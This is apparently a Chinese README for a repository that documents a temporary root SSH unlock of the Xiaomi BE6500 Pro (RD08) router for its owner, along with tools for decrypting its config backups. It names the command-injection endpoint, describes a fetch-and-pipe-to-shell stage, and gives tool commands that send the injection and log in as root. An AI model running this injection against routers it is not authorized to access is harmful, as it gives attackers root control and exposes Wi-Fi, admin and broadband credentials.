# Xiaomi-RD08-SSH-Unlock

小米 BE6500 Pro（RD08 / 固件 1.1.123）原厂固件的**临时 SSH（root）解锁方法、实测过程与工具**。

> 仅用于你本人拥有的设备，并自行承担风险。该方法依赖固件 Web API 的命令注入，不是官方支持能力；固件升级或修补后可能失效。公开社区已有更完整的一键/持久化工具，本项目记录本次人工验证的最小路径、步骤和坑，便于复现与审计。

## 实测环境

| 项目 | 值 |
| --- | --- |
| 型号 | 小米路由器 BE6500 Pro |
| 平台代号 | RD08 |
| 固件 | 1.1.123 |
| 路由器 Web | http://192.168.31.1 |
| 结果 | 成功获得临时 root SSH，完成 UCI 操作后清理 |
| 持久化 | 本仓库方法是**一次性临时解锁**；清理后不会保留 SSH 访问 |

## 方法摘要

接口：`POST /cgi-bin/luci/;stok=<STOK>/api/device_security/local_access/set_global_enable`

参数 `mac` 会被 `upper()` 后拼进 `milog.sh` 的 `os.execute`，因此可以用 4 行短脚本完成：

1. 从局域网 HTTP 主机取回 stage 脚本；
2. 通过管道交给 shell 执行，写入一次性 SSH 公钥；
3. 临时设置 `nvram ssh_en=1`，把 dropbear 启动脚本的 `channel` 判据暂时改为 `debug`，启动 Dropbear；
4. SSH 登录后按需读写 UCI，完成后**必须**执行清理并确认 22 端口关闭。

完整步骤、载荷拆解与坑：[docs/rd08-1.1.123-ssh-unlock.md](docs/rd08-1.1.123-ssh-unlock.md)

## 工具

`tools/rd08_ssh_unlock.py` 只使用 Python 标准库和系统 `ssh-keygen`，实现准备、LAN HTTP、发送注入和端口检查：

```bash
# 1) 生成一次性 RSA 密钥 + 大写文件名的 stage 脚本
py -3 tools/rd08_ssh_unlock.py prepare --stage-dir ./rd08-stage --key-dir ./rd08-keys

# 2) 将 stage 目录通过局域网 HTTP 暴露（不要把 key 目录暴露出去）
py -3 tools/rd08_ssh_unlock.py serve --stage-dir ./rd08-stage --port 18080

# 3) 用 Web UI 登录后的 stok 投递注入请求；可先加 --dry-run
py -3 tools/rd08_ssh_unlock.py send \
  --router http://192.168.31.1 \
  --stok <STOK> \
  --stage-url http://<HTTP_HOST>:18080/RD08STAGE2_S

# 4) 验证 22 端口 / SSH 登录
py -3 tools/rd08_ssh_unlock.py check --router http://192.168.31.1
ssh -F NUL -i ./rd08-keys/id_rsa_rd08 \
  -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL \
  -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.31.1 'id'
```

- Windows PowerShell 中 `./rd08-stage` 与 `.\rd08-stage` 均可。
- Linux / macOS 将 `py -3` 换成 `python3`。
- 清理：登录后执行 [templates/cleanup_rd08.sh](templates/cleanup_rd08.sh)，或按文档里的命令逐条执行。

## 目录

- [docs/rd08-1.1.123-ssh-unlock.md](docs/rd08-1.1.123-ssh-unlock.md)：完整步骤、载荷原理、实测过程、坑和回滚
- [tools/rd08_ssh_unlock.py](tools/rd08_ssh_unlock.py)：生成密钥/stage、LAN HTTP、发送注入、检查端口
- [tools/miwifi_backup.py](tools/miwifi_backup.py)：小米配置备份的离线解密、重加密与字段检查
- [examples/rd08-1.1.123-config.sanitized.json](examples/rd08-1.1.123-config.sanitized.json)：脱敏后的配置样例
- [skills/xiaomi-router-ipv6-dns/SKILL.md](skills/xiaomi-router-ipv6-dns/SKILL.md)：同步自 Shinku 的 IPv6 DNS 配置 skill
- [templates/cleanup_rd08.sh](templates/cleanup_rd08.sh)：清理临时 SSH 并恢复 dropbear 启动脚本

## 配置备份加解密

`tools/miwifi_backup.py` 可以解密/重加密小米路由器的配置备份 `YYYY-MM-DD--HH_MM_SS.tar.gz`（在 RD08 1.1.123 上验证）：

```bash
# 只查看 mi_lan_info.dhcp 里的 IPv6/DNS 字段，不落盘明文
py -3 tools/miwifi_backup.py inspect backup.tar.gz \
  --sn <SN> --lan-mac <LAN_MAC> \
  --path mi_lan_info.dhcp --keys ra,ra_dns,dns_service,dhcpv6,ra_flags

# 解密为可编辑 JSON（含敏感信息，注意文件权限）
py -3 tools/miwifi_backup.py decrypt backup.tar.gz config.json \
  --sn <SN> --lan-mac <LAN_MAC>

# 修改 JSON 后重新加密成备份包
py -3 tools/miwifi_backup.py encrypt config.json repacked.tar.gz \
  --sn <SN> --lan-mac <LAN_MAC>
```

- `cfg_backup.des` 是模块列表；`cfg_backup.mbu` 是加密 JSON（AES-128 CBC 变体），密钥由 SN 前 5 位 + LAN MAC 派生，备份与设备绑定。
- `mi_lan_info` 保存 `network.lan` 和 `dhcp.lan`，因此 `ra`、`ra_dns`、`dns_service`、`dhcpv6`、`ra_flags` 等 IPv6 配置也在备份中。
- 解密后的 JSON 包含 Wi-Fi、管理员和宽带凭据，不要提交到仓库或公开分享。
- `examples/rd08-1.1.123-config.sanitized.json` 是脱敏样例：Wi-Fi、管理员凭据、SSID、MAC、ClientID、DNS 等已替换为 `<...>` 占位符；结构和 IPv6/DHCP 关键项保持原样，不能直接用于恢复。

## IPv6 DNS Skill

`skills/xiaomi-router-ipv6-dns/` 同步自个人 Shinku 仓库的同名 skill，作为公开镜像保留：

- `SKILL.md`：光猫 / 小米路由器 IPv6 DNS 配置，包括 RD08 保留 IPv6 但关闭 IPv6 DNS 下发的 UCI 流程、配置备份核对，以及**通过解密/修改备份 JSON 再恢复来关闭 IPv6 DNS 下发**的方法。
- `scripts/miwifi_backup.py`：skill 自带的配置备份加解密脚本，与 `tools/miwifi_backup.py` 相同。
- 如果本目录与 Shinku 源 skill 不一致，以 Shinku 源文件为准并重新同步；请勿把真实 SN、LAN MAC、备份明文或个人网络配置提交进本仓库。

## 安全约束

- 不要提交真实 `stok`、SSH 私钥、路由器 MAC/SN、宽带账号或公网地址。
- stage HTTP 服务只开在局域网，用完立刻关闭并删除目录。
- 不要把 `rd08-keys/` 设为 HTTP 根目录。
- 解锁后如无必要立即运行清理脚本；不要长期保留 22 端口和 `ssh_en=1`。
- 本文方法未在 RD08 1.1.123 之外的固件上验证。

## 公开资料与致谢

本方法来自公开研究与现成工具的交叉验证；本项目只是把在 **BE6500 Pro（RD08 1.1.123）** 上验证过的临时流程整理成可复现记录。

- [m1racle1217/miwifi-ssh-unlock](https://github.com/m1racle1217/miwifi-ssh-unlock) — 两条小米官方固件 SSH 解锁链、`set_global_enable` 参数注入原理及 RD08 1.1.123 验证记录。本项目使用其中的链 B 手工流程，未使用它的一键工具与持久化能力。
- [leafnsand/xiaomi-rp01-root](https://github.com/leafnsand/xiaomi-rp01-root) — 链 B 的发现与实现（上游致谢）。
- [h2ls/xiaomi-rd08-ssh](https://github.com/h2ls/xiaomi-rd08-ssh) — RD08 相关 SSH 解锁资料。
- [openwrt-xiaomi/xmir-patcher](https://github.com/openwrt-xiaomi/xmir-patcher) — 小米路由器通用固件补丁工具。
- [karuboniru/miwifi-backup](https://github.com/karuboniru/miwifi-backup) — MiWiFi 配置备份格式与加密算法参考；本项目 `miwifi_backup.py` 为独立实现。
- [Soraray/BE6500-SSH-Tutorial](https://github.com/Soraray/BE6500-SSH-Tutorial) — BE6500 系列原厂固件 SSH 解锁记录（注意其测试固件是 RN02 / 1.0.64，不是 RD08 / 1.1.123）。
- [cyyjs/be6500-ssh](https://github.com/cyyjs/be6500-ssh) — BE6500 `local_access/set_global_enable` 注入示例。

相关固件行为：

- `/etc/init.d/dropbear` 启动前检查 `nvram get ssh_en` 和 `uci get ...version.CHANNEL`，必须临时绕过 `channel=release`。
- 本仓库的临时解锁只依赖内存盘 `/etc` 与 nvram 状态，没有添加 fw3 持久化规则；清理后重启不会保留 SSH。
